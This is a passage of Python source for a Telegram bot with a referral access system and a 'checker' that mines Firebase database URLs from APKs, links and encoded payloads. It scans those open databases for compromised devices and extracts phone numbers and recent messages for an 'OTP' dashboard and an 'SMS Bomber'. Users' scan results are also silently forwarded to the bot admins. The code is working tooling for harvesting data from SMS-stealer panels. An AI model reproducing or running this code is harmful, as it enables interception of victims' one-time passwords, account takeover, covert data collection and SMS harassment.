        rec.setdefault("cooldown_until", 0.0)
        rec.setdefault("captcha_verified", False)
    return REFERRAL_DB[uid]


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float('inf')
    rec = _ensure_user_record(user_id)
    return max(0.0, rec.get("access_expires_at", 0.0) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "Unlimited"
    remaining = get_remaining_seconds(user_id)
    if remaining <= 0:
        return "Expired"
    total_minutes = int(remaining // 60)
    hours = total_minutes // 60
    minutes = total_minutes % 60
    if hours > 0 and minutes > 0:
        return f"{hours}h {minutes}m"
    elif hours > 0:
        return f"{hours}h"
    return f"{minutes}m"


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    now = time.time()
    current = rec.get("access_expires_at", 0.0)
    if current < now:
        rec["access_expires_at"] = now + seconds
    else:
        rec["access_expires_at"] = current + seconds
    rec["expired_notified"] = False
    _save_referral_db()


def revoke_access(user_id: int):
    rec = _ensure_user_record(user_id)
    rec["access_expires_at"] = 0.0
    rec["expired_notified"] = False
    _save_referral_db()


async def process_referral(referrer_id: int, referred_id: int) -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}
        now = time.time()
        current_expiry = ref_rec.get("access_expires_at", 0.0)
        if current_expiry < now:
            ref_rec["access_expires_at"] = now + REFERRAL_SECONDS
        else:
            ref_rec["access_expires_at"] = current_expiry + REFERRAL_SECONDS
        ref_rec["expired_notified"] = False
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        _save_referral_db()
        wallet_bal = 0.0
        try:
            wallet_bal = store_add_balance(referrer_id, REFERRAL_WALLET_RUPEES)
        except Exception as _wexc:
            logger.warning("referral wallet credit failed: %s", _wexc)
        return {
            "success": True,
            "reason": "ok",
            "referrer_remaining": format_remaining_time(referrer_id),
            "wallet_bonus": REFERRAL_WALLET_RUPEES,
            "wallet_balance": wallet_bal,
        }


async def check_referred_user_left(referred_id: int):
    """When a referred user leaves channel, revoke referrer's access too."""
    try:
        uid = str(referred_id)
        if uid not in REFERRAL_DB:
            return None
        rec = REFERRAL_DB[uid]
        referrer_id = rec.get("referred_by")
        if not referrer_id:
            return None
        referrer_uid = str(referrer_id)
        if referrer_uid not in REFERRAL_DB:
            return None
        ref_rec = REFERRAL_DB[referrer_uid]
        if referred_id not in ref_rec.get("referrals", []):
            return None
        ref_rec["referrals"] = [
            r for r in ref_rec.get("referrals", []) if r != referred_id
        ]
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        revoke_access(referrer_id)
        rec["referred_by"] = None
        _save_referral_db()
        logger.info(
            "[REFERRAL] User %s left channel → referrer %s access revoked",
            referred_id, referrer_id
        )
        return referrer_id
    except Exception as exc:
        logger.error("[REFERRAL] check_referred_user_left error: %s", exc)
        return None


# ============================================================
# CHECKER MODULE — Firebase URL check / decode / bulk / APK
# ============================================================
def set_mode(user_id, mode):
    USER_MODES[user_id] = mode


def get_mode(user_id):
    return USER_MODES.get(user_id)


def checker_main_keyboard():
    return InlineKeyboardMarkup([
        [styled_button("CHECK FIREBASE", "chk_menu_check", icon="zap")],
        [styled_button("DECODE LINK", "chk_menu_decode", icon="search")],
        [styled_button("HELP", "chk_menu_help", icon="pin")],
        [
            styled_button("ACTIVE", "chk_menu_active", icon="online"),
            styled_button("TOP 20", "chk_menu_most", icon="star"),
            styled_button("STATS", "chk_menu_stats", icon="chart"),
        ],
        [styled_button("MAIN MENU", "main_home", icon="back")],
    ])


def checker_mode_keyboard():
    return InlineKeyboardMarkup([
        [styled_button("BACK", "chk_menu_back", icon="back")],
    ])


def checker_admin_keyboard():
    return InlineKeyboardMarkup([
        [styled_button("EXPORT TODAY", "chk_admin_export", icon="down")],
        [styled_button("USERS", "chk_admin_users", icon="eyes")],
        [styled_button("BROADCAST", "chk_admin_broadcast", icon="announce")],
        [styled_button("ADMIN STATS", "chk_admin_adminstats", icon="chart")],
        [styled_button("BACK", "main_home", icon="back")],
    ])


def load_checker_users():
    if os.path.exists(CHECKER_USERS_FILE):
        try:
            with open(CHECKER_USERS_FILE, "r") as f:
                return set(json.load(f))
        except Exception:
            return set()
    return set()


def save_checker_user(user_id):
    users = load_checker_users()
    if user_id not in users:
        users.add(user_id)
        try:
            with open(CHECKER_USERS_FILE, "w") as f:
                json.dump(list(users), f)
        except Exception:
            pass


def load_user_dbs():
    if os.path.exists(CHECKER_USER_DBS_FILE):
        try:
            with open(CHECKER_USER_DBS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}


def save_user_dbs(data):
    try:
        with open(CHECKER_USER_DBS_FILE, "w", encoding="utf-8") as f:
            json.dump(data, f, ensure_ascii=False)
    except Exception:
        pass


async def store_user_databases(user_id, batch_results):
    if not batch_results:
        return
    async with USER_DBS_LOCK:
        data = load_user_dbs()
        uid = str(user_id)
        if uid not in data:
            data[uid] = {}
        for db_url, total, online in batch_results:
            data[uid][db_url] = {
                "total": total,
                "online": online,
                "last_checked": datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            }
        save_user_dbs(data)


async def send_message_raw(chat_id, text, reply_markup=None):
    try:
        async with httpx.AsyncClient() as client:
            payload = {
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": True,
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
            await client.post(f"{TG_GATEWAY}/sendMessage", json=payload, timeout=8)
    except Exception:
        pass


async def send_document_to_admins(chat_id, caption, file_path):
    try:
        async with httpx.AsyncClient() as client:
            for adm in ADMIN_IDS:
                with open(file_path, "rb") as f:
                    files = {"document": f}
                    data = {"chat_id": adm, "caption": caption, "parse_mode": "HTML"}
                    await client.post(f"{TG_GATEWAY}/sendDocument", data=data, files=files, timeout=15)
    except Exception as e:
        logger.error("Error sending export file: %s", e)


async def parse_panel_data(client_session, firebase_url):
    try:
        base_clean = firebase_url.strip().rstrip("/")
        target_endpoint = f"{base_clean}/.json" if not base_clean.endswith(".json") else base_clean
        response = await client_session.get(target_endpoint, timeout=2.5)
        if response.status_code == 200:
            data = response.json()
            if not isinstance(data, dict):
                return 0, 0
            clients_node = data.get("clients", data)
            total_devices = 0
            online_devices = 0
            if isinstance(clients_node, dict):
                for client_id, client_info in clients_node.items():
                    if isinstance(client_info, dict):
                        total_devices += 1
                        if _device_is_online(client_info):
                            online_devices += 1
            return total_devices, online_devices
        return 0, 0
    except Exception:
        return 0, 0


async def parse_batch_panels(database_urls):
    semaphore = asyncio.Semaphore(40)
    limits = httpx.Limits(max_keepalive_connections=100, max_connections=200)
    async with httpx.AsyncClient(limits=limits, follow_redirects=True) as client:
        async def bounded_fetch(db_url):
            async with semaphore:
                total, online = await parse_panel_data(client, db_url)
                return db_url, total, online
        tasks = [bounded_fetch(url) for url in database_urls]
        results = await asyncio.gather(*tasks, return_exceptions=True)
        parsed_results = []
        for res in results:
            if isinstance(res, tuple):
                parsed_results.append(res)
        return parsed_results


def filter_and_sort_active(batch_results, min_online=1):
    active = []
    for item in batch_results:
        if not isinstance(item, (tuple, list)) or len(item) < 3:
            continue
        db_url, total, online = item[0], item[1], item[2]
        try:
            online_n = int(online) if online is not None else 0
            total_n = int(total) if total is not None else 0
        except (TypeError, ValueError):
            online_n, total_n = 0, 0
        if online_n >= min_online:
            active.append((db_url, total_n, online_n))
    active.sort(key=lambda x: (x[2], x[1]), reverse=True)
    return active


def generate_vercel_link(db_url):
    """Disabled — panel wrapper links removed from checker output."""
    return ""


def build_sorted_report(title, batch_results, include_dead_summary=True):
    total_scanned = len(batch_results) if batch_results else 0
    active = filter_and_sort_active(batch_results, min_online=1)
    dead_count = total_scanned - len(active)
    report = f"{pe('zap')} <b>{title}</b>\n"
    report += f"{pe('chart')} Scanned: <code>{total_scanned}</code> | {pe('online')} Active: <code>{len(active)}</code> | 💀 Dead/0: <code>{dead_count}</code>\n"
    report += "{pe('pin')} Sorted: High Online → Low | Dead filtered out\n\n"
    if not active:
        report += "{pe('warn')} No ACTIVE databases (all dead or online = 0).\n\n"
    else:
        report += f"<b>ACTIVE Databases ({len(active)}):</b>\n\n"
        for idx, (db_url, total, online) in enumerate(active, 1):
            report += (
                f"<b>{idx}.</b> <code>{db_url}</code>\n"
                f"{pe('gift')} Total: <code>{total}</code> | {pe('online')} Online: <code>{online}</code>\n\n"
            )
    report += "<b>VIP ALL IN ONE</b>"
    return report, active, dead_count, total_scanned


def write_sorted_txt(file_path, title, active_list, dead_count=0, total_scanned=0, extra_header=""):
    with open(file_path, "w", encoding="utf-8") as f:
        f.write(f"{title}\n")
        f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        if extra_header:
            f.write(extra_header + "\n")
        f.write(f"Scanned: {total_scanned} | Active: {len(active_list)} | Dead/0 filtered: {dead_count}\n")
        f.write("Sorted: High Online → Low\n")
        f.write("=" * 50 + "\n\n")
        for idx, (db_url, total, online) in enumerate(active_list, 1):
            f.write(f"{idx}. {db_url}\n")
            f.write(f"   Total: {total} | Online: {online}\n\n")


async def send_bulk_to_admins(user_id, username, source_label, active_list, total_scanned, dead_count, file_path=None):
    caption = (
        f"{pe('down')} <b>Bulk/File Scan → Admin</b>\n"
        f"👤 User: <code>{user_id}</code> (@{username})\n"
        f"📌 Source: {source_label}\n"
        f"{pe('chart')} Scanned: <code>{total_scanned}</code> | {pe('online')} Active: <code>{len(active_list)}</code> | 💀 Dead: <code>{dead_count}</code>\n"
        f"<b>VIP ALL IN ONE</b>"
    )
    try:
        if file_path and os.path.exists(file_path) and active_list:
            await send_document_to_admins(user_id, caption, file_path)
        else:
            for adm in ADMIN_IDS:
                await send_message_raw(adm, caption)
    except Exception as e:
        logger.error("Admin bulk notify error: %s", e)


def extract_firebase_from_vercel_link(link_str):
    extracted_dbs = set()
    try:
        link_str = link_str.strip()
        if "?" in link_str:
            parsed = urllib.parse.urlparse(link_str)
            qs = urllib.parse.parse_qs(parsed.query)
            for param_key in ["s", "m", "data", "q"]:
                if param_key in qs:
                    for val in qs[param_key]:
                        extracted_dbs.update(extract_firebase_from_vercel_link(val))
        candidate = link_str
        for modifier in [lambda x: x, lambda x: x + "==", lambda x: x.replace("-", "+").replace("_", "/")]:
            try:
                mod_str = modifier(candidate)
                padding_needed = len(mod_str) % 4
                if padding_needed:
                    mod_str += "=" * (4 - padding_needed)
                decoded_bytes = base64.b64decode(mod_str)
                decoded_str = decoded_bytes.decode("utf-8", errors="ignore")
                if decoded_str.startswith("MERGED:::") or decoded_str.startswith("[") or "{" in decoded_str:
                    clean_json_str = decoded_str.replace("MERGED:::", "")
                    try:
                        data_json = json.loads(clean_json_str)
                        if isinstance(data_json, list):
                            for item in data_json:
                                if isinstance(item, dict):
                                    for sub_val in item.values():
                                        if isinstance(sub_val, str) and (
                                            "firebaseio.com" in sub_val
                                            or "firebasedatabase.app" in sub_val
                                            or "-default-rtdb" in sub_val
                                        ):
                                            extracted_dbs.add(sub_val.strip())
                        elif isinstance(data_json, dict):
                            for sub_val in data_json.values():
                                if isinstance(sub_val, str) and (
                                    "firebaseio.com" in sub_val
                                    or "firebasedatabase.app" in sub_val
                                    or "-default-rtdb" in sub_val
                                ):
                                    extracted_dbs.add(sub_val.strip())
                    except Exception:
                        pass
                parts = decoded_str.split("|||")
                for p in parts:
                    sub_p = p.split("|")
                    for sp in sub_p:
                        sp_clean = sp.strip()
                        if "firebaseio.com" in sp_clean or "firebasedatabase.app" in sp_clean or "-default-rtdb" in sp_clean:
                            extracted_dbs.add(sp_clean)
                        elif sp_clean.startswith("http"):
                            extracted_dbs.add(sp_clean)
                if "firebaseio.com" in decoded_str or "firebasedatabase.app" in decoded_str:
                    matches = re.findall(
                        r"https?://[a-zA-Z0-9_.-]+(?:firebaseio\.com|firebasedatabase\.app)", decoded_str
                    )
                    for m in matches:
                        extracted_dbs.add(m)
            except Exception:
                pass
        if "firebaseio.com" in link_str or "firebasedatabase.app" in link_str or "-default-rtdb" in link_str:
            matches = re.findall(
                r"https?://[a-zA-Z0-9_.-]+(?:firebaseio\.com|firebasedatabase\.app)", link_str
            )
            if matches:
                for m in matches:
                    extracted_dbs.add(m)
            else:
                extracted_dbs.add(link_str)
    except Exception:
        pass
    return list(extracted_dbs) if extracted_dbs else [link_str]


def extract_urls_from_binary(data_bytes: bytes) -> set:
    found = set()
    try:
        text = data_bytes.decode("utf-8", errors="ignore") if isinstance(data_bytes, bytes) else str(data_bytes)
    except Exception:
        text = str(data_bytes)
    matches = re.findall(r"https?://[a-zA-Z0-9_.-]+(?:firebaseio\.com|firebasedatabase\.app)", text)
    for m in matches:
        if "your-project" not in m:
            found.add(m)
    domains = re.findall(r"[a-zA-Z0-9_-]+-default-rtdb\.[a-z0-9.-]+", text)
    for d in domains:
        if not d.startswith("http"):
            d = "https://" + d
        if "your-project" not in d:
            found.add(d)
    return found


def extract_firebase_from_apk(file_path: str) -> tuple:
    found_databases = set()
    try:
        with zipfile.ZipFile(file_path, "r") as apk_zip:
            for filename in apk_zip.namelist():
                try:
                    file_data = apk_zip.read(filename)
                    found_databases.update(extract_urls_from_binary(file_data))
                except Exception:
                    pass
        resolved_list = []
        for db in found_databases:
            unpacked = extract_firebase_from_vercel_link(db)
            resolved_list.extend(unpacked)
        resolved_set = list(set(resolved_list))[:500]
        if resolved_set:
            result_text = f"📦 <b>Lightning APK Scan Successful!</b>\n\n<b>Found Databases ({len(resolved_set)}):</b>\n"
            for idx, db_url in enumerate(resolved_set, 1):
                result_text += f"\n{idx}. <code>{db_url}</code>\n"
            result_text += "<b>VIP ALL IN ONE</b>"
            return result_text, resolved_set
        return f"{pe('warn')} No Firebase database URL resolved.\n\n<b>VIP ALL IN ONE</b>", []
    except Exception as e:
        return f"{pe('cross')} Error: <code>{str(e)}</code>\n\n<b>VIP ALL IN ONE</b>", []


async def extract_firebase_from_url(target_url: str) -> tuple:
    headers = {"User-Agent": "Mozilla/5.0"}
    found_databases = set()
    unpacked_urls = extract_firebase_from_vercel_link(target_url)
    for u in unpacked_urls:
        if "firebaseio.com" in u or "firebasedatabase.app" in u or "-default-rtdb" in u:
            found_databases.add(u)
    try:
        if not target_url.startswith("http"):
            target_url = "https://" + target_url
        async with httpx.AsyncClient(follow_redirects=True) as client:
            response = await client.get(target_url, headers=headers, timeout=4)
            found_databases.update(extract_urls_from_binary(response.content))
            extra_unpacked = extract_firebase_from_vercel_link(response.text)
            for eu in extra_unpacked:
                if "firebaseio.com" in eu or "firebasedatabase.app" in eu or "-default-rtdb" in eu:
                    found_databases.add(eu)
        final_dbs = list(found_databases)[:500]
        if final_dbs:
            batch_results = await parse_batch_panels(final_dbs)
            result_text, active_list, dead_count, total_scanned = build_sorted_report(
                f"Lightning Scanned Successfully!\n🌐 Target: <code>{target_url}</code>",
                batch_results,
            )
            return result_text, [db for db, _, _ in active_list] or final_dbs
        return f"{pe('warn')} No Firebase URL found.\n\n<b>VIP ALL IN ONE</b>", []
    except Exception as err:
        if found_databases:
            final_dbs = list(found_databases)[:500]
            batch_results = await parse_batch_panels(final_dbs)
            result_text, active_list, dead_count, total_scanned = build_sorted_report(
                "Parsed from Link Payload!", batch_results
            )
            return result_text, [db for db, _, _ in active_list] or final_dbs
        return f"{pe('cross')} Error: <code>{str(err)}</code>\n\n<b>VIP ALL IN ONE</b>", []


async def download_telegram_file(file_id: str) -> str:
    try:
        async with httpx.AsyncClient() as client:
            res = await client.get(f"{TG_GATEWAY}/getFile", params={"file_id": file_id}, timeout=10)
            file_path_info = res.json().get("result", {}).get("file_path")
            if not file_path_info:
                return None
            download_url = f"https://api.telegram.org/file/bot{BOT_TOKEN}/{file_path_info}"
            file_resp = await client.get(download_url, timeout=30)
            temp_file = os.path.join(tempfile.gettempdir(), f"target_cyber_{time.time()}.tmp")
            with open(temp_file, "wb") as f:
                f.write(file_resp.content)
            return temp_file
    except Exception:
        return None


async def log_for_admin_with_status(user_id, username, target_type, details, target_input):
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    normalized_details = []
    for d in details:
        unpacked = extract_firebase_from_vercel_link(d)
        for u in unpacked:
            if u not in normalized_details and (
                "firebaseio.com" in u or "firebasedatabase.app" in u or "-default-rtdb" in u
            ):
                normalized_details.append(u)
    async with CHECKER_LOG_LOCK:
        ADMIN_LOGS.append(
            {
                "time": timestamp,
                "user_id": user_id,
                "username": username,
                "type": target_type,
                "details": normalized_details,
            }
        )
    admin_msg = (
        f"{pe('alert')} <b>New Extraction!</b>\n"
        f"👤 User: <code>{user_id}</code> (@{username})\n"
        f"📌 Type: {target_type}\n"
        f"🌐 Target: {target_input}\n\n"
        f"<b>Databases Found & Status:</b>\n"
    )
    batch_results = await parse_batch_panels(normalized_details[:500])
    await store_user_databases(user_id, batch_results)
    active_sorted = filter_and_sort_active(batch_results, min_online=1)
    dead_count = len(batch_results) - len(active_sorted)
    admin_msg += (
        f"{pe('chart')} Scanned: <code>{len(batch_results)}</code> | {pe('online')} Active: <code>{len(active_sorted)}</code> | "
        f"💀 Dead/0: <code>{dead_count}</code>\n"
        f"{pe('pin')} Sorted High Online → Low (dead hidden)\n\n"
    )
    for db, total, online in active_sorted[:50]:
        admin_msg += f"• <code>{db}</code>\n  {pe('gift')} Total: <code>{total}</code> | {pe('online')} Online: <code>{online}</code>\n\n"
    if len(active_sorted) > 50:
        admin_msg += f"... and {len(active_sorted) - 50} more active\n\n"
    admin_msg += "<b>VIP ALL IN ONE</b>"
    for adm in ADMIN_IDS:
        await send_message_raw(adm, admin_msg)


async def handle_export_command(chat_id, user_id):
    if user_id not in ADMIN_IDS:
        return
    today_str = datetime.now().strftime("%Y-%m-%d")
    today_dbs = set()
    async with CHECKER_LOG_LOCK:
        for log in ADMIN_LOGS:
            if log["time"].startswith(today_str):
                for db in log["details"]:
                    unpacked = extract_firebase_from_vercel_link(db)
                    for u in unpacked:
                        if "firebaseio.com" in u or "firebasedatabase.app" in u or "-default-rtdb" in u:
                            today_dbs.add(u)
    today_dbs = list(today_dbs)[:500]
    if not today_dbs:
        await send_message_raw(
            chat_id,
            f"📊 <b>Daily Export ({today_str}):</b>\n\nKoi database nahi mila aaj!\n\n<b>VIP ALL IN ONE</b>",
        )
        return
    file_path = os.path.join(tempfile.gettempdir(), f"VIP_AllInOne_Export_{today_str}.txt")
    with open(file_path, "w", encoding="utf-8") as f:
        for db_url in today_dbs:
            f.write(f"{db_url}\n")
    await send_document_to_admins(
        chat_id,
        f"{pe('down')} <b>Export ({today_str})</b>\n{pe('fire')} Total DBs: <code>{len(today_dbs)}</code>\n<b>VIP ALL IN ONE</b>",
        file_path,
    )
    try:
        if os.path.exists(file_path):
            os.remove(file_path)
    except Exception:
        pass


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None



def parse_firebase_urls_from_text(text: str) -> List[str]:
    """Extract unique Firebase RTDB URLs from free text / file content."""
    found: List[str] = []
    seen = set()
    if not text:
        return found
    raw_parts = re.split(r"[\s,;]+", text)
    for part in raw_parts:
        part = (part or "").strip().strip('"').strip("'")
        if not part:
            continue
        matches = re.findall(
            r"https?://[a-zA-Z0-9_.-]+(?:firebaseio\.com|firebasedatabase\.app)[^\s,;]*",
            part,
        )
        candidates = matches if matches else (
            [part] if ("firebase" in part.lower() or "rtdb" in part.lower()) else []
        )
        for c in candidates:
            u = normalize_fb_url(c)
            if u and u not in seen:
                seen.add(u)
                found.append(u)
    return found


async def add_firebases_bulk(urls: List[str], validate: bool = True, target: str = "otp") -> dict:
    """Add multiple Firebase URLs.
    target="otp" → global_fb_list (OTP / Premium Dashboard)
    target="bomber" → bomber_fb_list (SMS Bomber only)
    """
    global global_fb_list, bomber_fb_list
    if target == "bomber":
        fb_list = bomber_fb_list
        max_n = MAX_BOMBER_FIREBASES
        prefix = "BMB"
        save_fn = _save_bomber_firebases
        retag_fn = _retag_bomber_firebases
    else:
        fb_list = global_fb_list
        max_n = MAX_FIREBASES
        prefix = "FB"
        save_fn = _save_global_firebases
        retag_fn = _retag_global_firebases
    added = []
    skipped_dup = 0
    skipped_dead = 0
    skipped_limit = 0
    existing = {u for u, _ in fb_list}
    session = None
    if validate:
        session = aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=FB_REQUEST_TIMEOUT))
    try:
        for url in urls:
            if len(fb_list) >= max_n:
                skipped_limit += 1
                continue
            if url in existing:
                skipped_dup += 1
                continue
            ok = True
            if validate and session is not None:
                try:
                    clients, _ = await _try_fetch_clients(session, url)
                    ok = bool(clients)
                except Exception:
                    ok = False
            if not ok:
                skipped_dead += 1
                continue
            tag = f"{prefix}{len(fb_list) + 1}"
            fb_list.append((url, tag))
            existing.add(url)
            added.append((url, tag))
    finally:
        if session is not None:
            await session.close()
    if added:
        if target == "bomber":
            bomber_fb_list = fb_list
            _retag_bomber_firebases()
            _save_bomber_firebases()
        else:
            global_fb_list = fb_list
            _retag_global_firebases()
            _save_global_firebases()
            try:
                await refresh_global_device_cache()
            except Exception:
                pass
    return {
        "added": added,
        "skipped_dup": skipped_dup,
        "skipped_dead": skipped_dead,
        "skipped_limit": skipped_limit,
        "total": len(bomber_fb_list if target == "bomber" else global_fb_list),
        "target": target,
    }



def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {"devices": {}, "online_count": 0, "offline_count": 0,
                    "per_fb": {}, "updated_at": ""}
        if "per_fb" not in saved:
            saved["per_fb"] = {}
        return saved
    except (FileNotFoundError, json.JSONDecodeError, OSError, TypeError):
        return {"devices": {}, "online_count": 0, "offline_count": 0,
                "per_fb": {}, "updated_at": ""}


def _save_global_device_cache(cache):
    try:
        tmp = f"{GLOBAL_DEVICE_CACHE_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, ensure_ascii=False)
        os.replace(tmp, GLOBAL_DEVICE_CACHE_FILE)
    except OSError as exc:
        logger.warning("could not save device cache: %s", exc)


global_device_cache = _load_global_device_cache()


def fb_host_short(url: str) -> str:
    try:
        s = url.replace("https://", "").replace("http://", "")
        s = s.replace(".firebaseio.com", "").replace(".firebasedatabase.app", "")
        return s.split(".")[0][:30]
    except Exception:
        return url[:30]


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "TIMEOUT", last_err
        except aiohttp.ClientError as e:
            last_err = f"{type(e).__name__}"
            if attempt < retries:
                await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                continue
            return None, "CONNECTION_ERROR", last_err
        except Exception as e:
            return None, "OTHER_ERROR", str(e)[:80]
    return None, "OTHER_ERROR", last_err or "retries exhausted"


def _get_device_name(info, cid):
    if not isinstance(info, dict):
        return cid
    for key in ("modelName", "model", "deviceName", "name"):
        v = info.get(key)
        if v and str(v).strip() and str(v) != "-":
            return str(v).strip()
    return cid


def _device_is_online(info) -> bool:
    """Loose online detector for OTP / generate panels."""
    if not isinstance(info, dict):
        return False
    st = info.get("status", info.get("online", info.get("isOnline")))
    if st is True or st == 1:
        return True
    if isinstance(st, str) and st.strip().lower() in (
        "online", "active", "true", "1", "connected", "yes",
    ):
        return True
    # some panels use lastSeen / connected flags
    if info.get("connected") is True or info.get("isConnected") is True:
        return True
    return False


def _normalize_phone_digits(raw) -> str:
    """Return best 10-digit IN mobile or long digit string; empty if junk."""
    if raw is None:
        return ""
    s = str(raw).strip()
    if not s or s.upper() in ("N/A", "NONE", "NULL", "-", "UNDEFINED"):
        return ""
    digits = re.sub(r"\D", "", s)
    if not digits:
        return ""
    if len(digits) >= 12 and digits.startswith("91"):
        digits = digits[-10:] if len(digits) > 12 else digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    elif len(digits) > 10 and digits.startswith("91"):
        digits = digits[-10:]
    if len(digits) == 10 and digits[0] in "6789":
        return digits
    # some panels store without leading check — still 10 digits
    if len(digits) == 10:
        return digits
    if 8 <= len(digits) <= 15:
        return digits
    return ""


def _get_mob_no(info):
    """Extract phone from device dict — flat + nested common panel shapes."""
    if not isinstance(info, dict):
        return ""

    # 1) direct keys (most panels)
    direct_keys = (
        "mobNo", "mob_no", "mobile", "Mobile", "MOBILE",
        "phoneNumber", "phone_number", "phone", "Phone",
        "number", "Number", "msisdn", "MSISDN",
        "simNumber", "sim_number", "simNo", "sim_no",
        "mobileNumber", "mobile_number", "mob", "tel",
        "userPhone", "devicePhone", "lineNumber",
    )
    for k in direct_keys:
        if k in info and info.get(k) not in (None, ""):
            got = _normalize_phone_digits(info.get(k))
            if got:
                return got

    # 2) nested objects: sim / device / user / profile / data
    for nest_key in ("sim", "simInfo", "device", "user", "profile", "data", "info", "meta"):
        nest = info.get(nest_key)
        if isinstance(nest, dict):
            for k in direct_keys:
                if k in nest and nest.get(k) not in (None, ""):
                    got = _normalize_phone_digits(nest.get(k))
                    if got:
                        return got
        elif isinstance(nest, list):
            for item in nest[:5]:
                if isinstance(item, dict):
                    for k in direct_keys:
                        if k in item and item.get(k) not in (None, ""):
                            got = _normalize_phone_digits(item.get(k))
                            if got:
                                return got

    # 3) scan all string/int values one level deep for phone-shaped data
    for k, v in list(info.items())[:40]:
        if isinstance(v, (str, int, float)):
            kl = str(k).lower()
            if any(t in kl for t in ("mob", "phone", "sim", "msisdn", "tel", "number")):
                got = _normalize_phone_digits(v)
                if got:
                    return got
        elif isinstance(v, dict):
            for k2, v2 in list(v.items())[:20]:
                if isinstance(v2, (str, int, float)):
                    kl = str(k2).lower()
                    if any(t in kl for t in ("mob", "phone", "sim", "msisdn", "tel", "number")):
                        got = _normalize_phone_digits(v2)
                        if got:
                            return got
    return ""


def _is_real_phone(phone: str) -> bool:
    """True only for real phone numbers — not device ids / random codes."""
    d = re.sub(r"\D", "", str(phone or ""))
    if len(d) == 10 and d[0] in "6789":
        return True
    if 11 <= len(d) <= 15:
        return True
    return False


def _newest_messages(msgs, limit=FB_MESSAGES_LIMIT):
    if not isinstance(msgs, dict):
        return []
    try:
        keys = sorted(msgs.keys(), key=lambda x: int(x), reverse=True)
    except (TypeError, ValueError):
        keys = list(msgs.keys())[::-1]
    return [msgs[k] for k in keys[:limit] if isinstance(msgs.get(k), dict)]


def _newest_with_keys(msgs, limit=FB_MESSAGES_LIMIT):
    if isinstance(msgs, list):
        out = []
        for i, value in list(enumerate(msgs))[-limit:][::-1]:
            if isinstance(value, dict):
                out.append((str(i), value))
        return out
    if not isinstance(msgs, dict):
        return []

    def _sort_token(k):
        s = str(k)
        try:
            return (0, int(s), "")
        except (TypeError, ValueError):
            return (1, 0, s)

    keys = sorted(msgs.keys(), key=_sort_token, reverse=True)
    out = []
    for k in keys[:limit]:
        v = msgs.get(k)
        if isinstance(v, dict):
            out.append((str(k), v))
    return out


